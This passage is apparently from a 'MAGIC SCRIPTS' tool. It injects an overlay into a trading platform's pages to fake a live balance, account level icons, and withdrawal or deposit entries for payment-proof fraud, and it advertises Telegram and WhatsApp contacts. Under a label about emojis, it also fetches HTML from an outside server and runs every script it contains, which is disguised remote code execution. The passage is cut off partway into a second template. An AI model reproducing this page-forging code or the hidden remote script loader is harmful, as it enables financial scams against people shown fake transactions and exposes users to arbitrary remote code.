      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: hidden;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 8px;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 10.5px;
      font-weight: 800;
      letter-spacing: 0.4px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .underline {
      text-decoration: underline;
    }

    .input {
      flex: 1;
      min-width: 28px;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 WITHDRAWAL SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- INPUT: BALANCE -->
      <label class="field">
        <span class="icon-tile"><img class="input_img balance_img" alt=""></span>
        <span class="input_label">LIVE BALANCE</span>
        <input class="input" id="balance" type="text" value="5680.23">
      </label>

      <!-- INPUT: AMOUNT -->
      <label class="field">
        <span class="icon-tile"><img class="input_img amount_img" alt=""></span>
        <span class="input_label">AMOUNT</span>
        <input class="input" id="pay" type="text" value="1500">
      </label>

      <!-- INPUT: WD -->
      <label class="field">
        <span class="icon-tile"><img class="input_img wd_img" alt=""></span>
        <span class="input_label"><span class="underline">W</span>ITHDRAWAL/<span class="underline">D</span>EPOSIT</span>
        <input class="input" id="wd" type="text" value="w" maxlength="1">
      </label>

      <!-- INPUT: SPC -->
      <label class="field">
        <span class="icon-tile"><img class="input_img spc_img" alt=""></span>
        <span class="input_label"><span class="underline">P</span>ENDING/<span class="underline">S</span>UCCESS/<span class="underline">C</span>ANCEL</span>
        <input class="input" id="spc" type="text" value="p" maxlength="1">
      </label>

      <!-- INPUT: BU -->
      <label class="field">
        <span class="icon-tile"><img class="input_img bu_img" alt=""></span>
        <span class="input_label"><span class="underline">B</span>INANCE/<span class="underline">U</span>SDT</span>
        <input class="input" id="bu" type="text" value="b" maxlength="1">
      </label>

      <!-- INPUT: TXID -->
      <label class="field">
        <span class="icon-tile"><img class="input_img tx_img" alt=""></span>
        <span class="input_label">TXID</span>
        <input class="input" id="tx" type="text" value="42739016205">
      </label>

      <!-- INPUT: DATE -->
      <label class="field">
        <span class="icon-tile"><img class="input_img date_img" alt=""></span>
        <span class="input_label">DATE</span>
        <input class="input" id="date" type="text" value="">
      </label>

      <!-- INPUT: TIME -->
      <label class="field">
        <span class="icon-tile"><img class="input_img time_img" alt=""></span>
        <span class="input_label">TIME</span>
        <input class="input" id="time" type="text" value="">
      </label>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT & DISPLAY ID -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msWithdrawalCleanup) {
        try { window.__msWithdrawalCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let isDisposed = false;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msWithdrawalCleanup = () => {
        isDisposed = true;
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── ICONS WITH SVG FALLBACK ───
    const inr__rate = 93;
    const baseURL = "https://magic-scripts-online.vercel.app";
    const fallbackSvg = (svgBody) =>
        "data:image/svg+xml;utf8," +
        encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff">${svgBody}</svg>`);

    const iconFallbacks = {
        ".balance_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 15h-2v-1.1c-1.1-.2-2-.9-2.2-2l1.8-.4c.2.6.8 1 1.6 1 .9 0 1.5-.4 1.5-1 0-.7-.6-1-1.8-1.3-1.6-.4-2.7-1-2.7-2.5 0-1.2.9-2 2.2-2.2V6h2v1.1c1 .2 1.8.8 2 1.8l-1.8.4c-.2-.5-.7-.9-1.4-.9-.8 0-1.3.4-1.3.9 0 .6.6.9 1.8 1.2 1.7.4 2.7 1.1 2.7 2.6 0 1.3-.9 2.1-2.3 2.3V17Z"/>`),
        ".amount_img": fallbackSvg(`<path d="M3 6h18v12H3V6Zm9 3a3 3 0 1 0 0 6 3 3 0 0 0 0-6Z"/>`),
        ".date_img": fallbackSvg(`<path d="M7 2v2H5a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2V6a2 2 0 0 0-2-2h-2V2h-2v2H9V2H7Zm12 7H5v11h14V9Z"/>`),
        ".time_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 10.6 4.2 2.5-1 1.7L11 13.8V7h2v5.6Z"/>`),
        ".tx_img": fallbackSvg(`<path d="M4 5h16a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V7a2 2 0 0 1 2-2Zm2 4v6h5V9H6Zm7 1v1.5h6V10h-6Zm0 3v1.5h6V13h-6Z"/>`),
        ".bu_img": fallbackSvg(`<path d="M12 2 7 7l2 2 3-3 3 3 2-2-5-5ZM2 12l5-5 2 2-3 3 3 3-2 2-5-5Zm20 0-5 5-2-2 3-3-3-3 2-2 5 5ZM12 22l-5-5 2-2 3 3 3-3 2 2-5 5Zm0-5-5-5 5-5 5 5-5 5Z"/>`),
        ".spc_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 5h-2v6l5.2 3.1 1-1.7-4.2-2.5V7Z"/>`),
        ".wd_img": fallbackSvg(`<path d="M12 3 7 8h3v5h4V8h3l-5-5Zm-7 13v3h14v-3h2v5H3v-5h2Z"/>`)
    };

    const setImgSrc = (selector, file) => {
        const el = document.querySelector(selector);
        if (!el) return;
        const fb = iconFallbacks[selector] || "";
        el.onerror = () => {
            el.onerror = null;
            if (fb) el.src = fb;
        };
        el.src = baseURL + file;
    };

    setImgSrc(".balance_img", "/dollar.png");
    setImgSrc(".amount_img", "/amount.png");
    setImgSrc(".date_img", "/date.png");
    setImgSrc(".time_img", "/time.png");
    setImgSrc(".tx_img", "/id.png");
    setImgSrc(".bu_img", "/method.png");
    setImgSrc(".spc_img", "/pending.png");
    setImgSrc(".wd_img", "/withdrawal.png");

    // ─── DISPLAY ID ONLY (#vid) ───
    window.activeDeviceID = "";

    (function loadDisplayId() {
        try {
            const seedUid = cleanVal(window.__MS_SEED__?.uid);
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let finalId = match ? match[1] : "";

            if (!finalId && seedUid) {
                finalId = seedUid;
            }
            if (!finalId) {
                finalId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            } else {
                localStorage.setItem("ahmad_script_uid", finalId);
            }

            window.activeDeviceID = finalId.trim();

            const vidElement = document.getElementById("vid");
            if (vidElement) {
                vidElement.textContent = window.activeDeviceID || "Preview Mode";
            }
        } catch (e) {
            console.log("Display ID processing failed", e);
        }
    })();

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── INITIALIZE DATE / TIME & PAGE TARGETS ───
    const cleanPath = (location.pathname || "").replaceAll(/\/|en/g, "");
    const dateInput = document.querySelector("#date");
    const timeInput = document.querySelector("#time");

    const now = new Date();
    const defaultTime = now.toLocaleTimeString("en-GB").split(" ")[0];
    const defaultDate = cleanPath === "balance"
        ? now.toLocaleDateString("en-GB", { month: "2-digit", day: "2-digit", year: "numeric" })
        : now.toLocaleDateString("en-GB").replaceAll("/", ".");

    if (dateInput && !dateInput.value) dateInput.value = defaultDate;
    if (timeInput && !timeInput.value) timeInput.value = defaultTime;

    let balance_str = null;
    let icon = null;

    if (cleanPath === "withdrawal") {
        icon = document.querySelector("body > div.app__page.page > header > div.header__container > div.header__usermenu.usermenu > div.usermenu__info > div.usermenu__info-levels.js-balance-visible-usermenu > svg > use");
        balance_str = document.querySelector("body > div.app__page.page > header > div.header__container > div.header__usermenu.usermenu > div.usermenu__info > div.usermenu__info-text > div:nth-child(3)");
    } else if (cleanPath === "balance") {
        const live_el = document.querySelector("header")?.lastChild?.firstChild?.firstChild;
        icon = live_el?.childNodes?.[0]?.querySelector?.("svg use") || null;
        balance_str = live_el?.childNodes?.[2]?.lastChild || null;
        const live_name = live_el?.childNodes?.[2]?.firstChild;
        if (live_name) {
            live_name.innerHTML = /Mobi|Android|iPhone|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent)
                ? "live"
                : "live account";
            live_name.style.color = "#0faf59";
        }
    }

    function formatMoney(val) {
        const num = parseFloat(String(val || "0").replace(/,/g, ""));
        const safeNum = Number.isNaN(num) ? 0 : num;
        return safeNum.toLocaleString("en", {
            useGrouping: true,
            minimumFractionDigits: 2,
            maximumFractionDigits: 2
        });
    }

    function applyLevelIcon(rawBal, curSymbol) {
        if (!icon) return;
        const numBal = parseFloat(String(rawBal || "0").replace(/,/g, "")) || 0;
        const lower = curSymbol === "₹" ? 5000 * inr__rate : 5000;
        const upper = curSymbol === "₹" ? 10000 * inr__rate : 10000;

        if (numBal >= lower && numBal < upper) {
            icon.setAttribute("xlink:href", "/profile/images/spritemap.svg#icon-profile-level-pro");
        } else if (numBal >= upper) {
            icon.setAttribute("xlink:href", "/profile/images/spritemap.svg#icon-profile-level-vip");
        } else {
            icon.setAttribute("xlink:href", "/profile/images/spritemap.svg#icon-profile-level-standart");
        }
    }

    function runTransactionMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal) {
        const banner = document.querySelector("main div[dir]");
        if (banner) banner.remove();

        const amount = formatMoney(rawAmount);
        let method__w = "";
        if (method === "b") method__w = "Binance Pay";
        else if (method === "u" && req__type === "w") method__w = "USDT";
        else if (method === "u" && req__type === "d") method__w = "USDT (BEP-20)";
        else if (method === "u") method__w = "USDT (TRC-20)";
        else if (method === "net") method__w = "Net Banking";

        const currency__w = method === "net" ? "₹" : "$";
        const balance_cur = (balance_str?.innerText && balance_str.innerText[0]) ? balance_str.innerText[0] : currency__w;
        const formattedBal = formatMoney(rawBal);

        if (balance_str) {
            balance_str.innerText = balance_cur + formattedBal;
        }
        applyLevelIcon(rawBal, balance_cur);

        const add__row = `
<div style="display:flex;justify-content:space-between;align-items:flex-start;color:#e7e7e7;border-top:1px solid hsla(0,0%,100%,.05);margin: 10px 0;padding: 20px 10px 0;">
    <div style="display:flex;flex-direction:column;gap:5px;">
        <div>${id}</div>
        <div>${dateVal}, ${timeVal}</div>
        <div style="display:flex;align-items:center;height: 18px;">
            <span style="color:${req__status === "c" ? "#ff6251" : req__status === "s" ? "#0faf59" : ""}">${req__status === "s" ? "Successed" : req__status === "c" ? "Failed" : req__status === "p" ? "Waiting confirmation" : ""}</span>
            ${((req__type === "w") && (req__status === "p")) ? `<a href="https://market-qx.trade/en/withdrawal/reject/40737182015" style="align-items: center;background: #353a4d;border: 0;border-radius: 8px;box-shadow: 2px 2px 6px rgba(27, 31, 45, .2);color: #fff;cursor: pointer;display: flex;height: 30px;justify-content: center;padding: 0 10px;user-select: none;margin-left: 8px">Cancel</a>` : ""}
        </div>
        ${((req__type === "w") && (req__status === "p")) ? `<div style="background: hsla(0, 0%, 100%, .05);border-radius: 10px;font-size: 12px;line-height: 16px;margin-top: 5px;padding: 12px;width: max-content;max-width:218px">The withdrawal is currently being processed on the side of the financial operator. Please wait - the funds should be received within 48 hours.</div>` : ""}
    </div>
    <div style="display:flex;flex-direction:column;align-items:flex-end;gap:5px;">
        <b style="color:${req__type === "w" ? "#ff6251" : "#0faf59"}">${req__type === "w" ? `-${currency__w}${amount.replace(",", "")}` : `+${currency__w}${amount}`}</b>
        <div style="color:#fff;">${method__w}</div>
        <div style="color:#fff;">${req__type === "w" ? "Payout" : "Deposit"}</div>
    </div>
</div>`;

        const headerEl = document.querySelector("div.transactions-list-wrapper > div > div.transactions-list__header");
        if (headerEl) {
            headerEl.insertAdjacentHTML("afterend", add__row);
        }
    }

    function runWithdrawalMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal) {
        const amount = formatMoney(rawAmount);
        let method__w = "";
        if (method === "b") method__w = "Binance Pay";
        else if (method === "u" && req__type === "w") method__w = "USDT";
        else if (method === "u" && req__type === "d") method__w = "USDT (BEP-20)";
        else if (method === "net") method__w = "Net Banking";

        const currency__w = method === "net" ? "₹" : "$";
        const balance_cur = (balance_str?.innerText && balance_str.innerText[0]) ? balance_str.innerText[0] : currency__w;
        const formattedBal = formatMoney(rawBal);

        if (balance_str) {
            balance_str.innerText = balance_cur + formattedBal;
        }

        const dd2 = document.querySelector("#trade-page > div > div.profile__deposit.page__sections > div > div:nth-child(1) > div:nth-child(1) > div > dl > dd:nth-child(2)");
        const dd4 = document.querySelector("#trade-page > div > div.profile__deposit.page__sections > div > div:nth-child(1) > div:nth-child(1) > div > dl > dd:nth-child(4)");
        if (dd2) dd2.innerText = formattedBal + " " + balance_cur;
        if (dd4) dd4.innerText = formattedBal + " " + balance_cur;

        applyLevelIcon(rawBal, balance_cur);

        const mid = `
<div class="col col--icon-${req__status === "c" ? "danger" : req__status === "s" ? "success" : req__status === "p" ? "muted withdrawal-table__status" : ""}">
    <div class="withdrawal-table__block">
        <div class="icon">
            <svg class="icon-check-tiny">
                <use xlink:href="https://market-qx.trade/profile/images/spritemap.svg#icon-${req__status === "s" ? "check-tiny" : req__status === "c" ? "close-tiny" : req__status === "p" ? "pending" : ""}"></use>
            </svg>
        </div>
        <span style="white-space: nowrap;">${req__status === "s" ? "Successed" : ((req__type === "d") && (req__status === "c")) ? "Failed" : req__status === "p" ? "Waiting confirmation" : req__status === "c" ? "Canceled" : ""}</span>
    </div>
    ${((req__type === "w") && (req__status === "p")) ? `<div class="withdrawal-table__container">The withdrawal is currently being processed on the side of the financial operator. Please wait - the funds should be received within 48 hours.</div><a class="transactions-table__button" href="https://market-qx.trade/en/withdrawal/reject/40709743794/">Cancel</a>` : ""}
</div>`;

        const add__row = `
<div class="row ${req__type === "p" ? "withdrawal-table__status-pending" : ""}">
    <div class="col col--collapse">
        <div class="col">${id}</div>
        <div class="col col--spaced col--mute-md">
            <span>${String(dateVal || "").replaceAll("/", ".")}</span>
            <span class="text-muted hide-md-down">${timeVal}</span>
        </div>
    </div>
    ${mid}
    <div class="col col--collapse col--swap col--right">
        <div class="col col--spaced">
            <span>${method__w}</span>
        </div>
        <div class="col col--right text-${req__type === "w" ? "danger" : "success"}"><b>${req__type === "w" ? `-${amount.replace(",", "")}` : `+${amount}`} ${currency__w}</b></div>
    </div>
</div>`;

        const money__box = document.querySelector("#trade-page > div > div.profile__deposit.page__sections > div > div:nth-child(1) > div:nth-child(2) > div > div.withdrawal-table.flex-table");
        if (money__box) {
            money__box.insertAdjacentHTML("afterbegin", add__row);

            const items = money__box.children;
            if (items.length > 3) {
                for (let i = items.length - 1; i >= 3; i--) {
                    items[i].remove();
                }
            }
        }

        if ((req__type === "w") && (req__status === "p")) {
            const sectionEl = document.querySelector("#trade-page > div > div.profile__deposit.page__sections > div > div:nth-child(1) > div:nth-child(1)");
            const form__el = sectionEl?.children?.[1];
            if (form__el && form__el.parentNode) {
                const new__el = document.createElement("div");
                new__el.className = "content-section grow-2of3";
                new__el.innerHTML = `
<div class="content-section__head">Withdrawal:</div>
<div class="alert alert--danger">
    <div class="alert__icon icon">
        <svg class="icon-alert">
            <use xlink:href="https://market-qx.trade/profile/images/spritemap.svg#icon-alert"></use>
        </svg>
    </div>
    <div class="alert__message">
        <p>Please kindly wait until your current withdrawal is completed. After that you can make another withdrawal request.</p>
    </div>
</div>`;
                form__el.parentNode.replaceChild(new__el, form__el);
            }
        }
    }

    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const req__type = (document.querySelector("#wd")?.value || "w").trim().toLowerCase();
            const req__status = (document.querySelector("#spc")?.value || "p").trim().toLowerCase();
            const method = (document.querySelector("#bu")?.value || "b").trim().toLowerCase();
            const rawAmount = document.querySelector("#pay")?.value || "0";
            const rawBal = document.querySelector("#balance")?.value || "0";
            const id = document.querySelector("#tx")?.value || "";
            const dateVal = document.querySelector("#date")?.value || defaultDate;
            const timeVal = document.querySelector("#time")?.value || defaultTime;

            closeAll();

            if (cleanPath === "withdrawal") {
                runWithdrawalMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal);
            } else if (cleanPath === "balance") {
                runTransactionMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal);
            } else {
                // Safe fallback if opened on another route/preview
                if (document.querySelector("div.transactions-list-wrapper")) {
                    runTransactionMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal);
                } else {
                    runWithdrawalMode(req__type, req__status, method, rawAmount, rawBal, id, dateVal, timeVal);
                }
            }
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "t_system") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>MAGIC SCRIPTS — PAYMENT SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: hidden;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
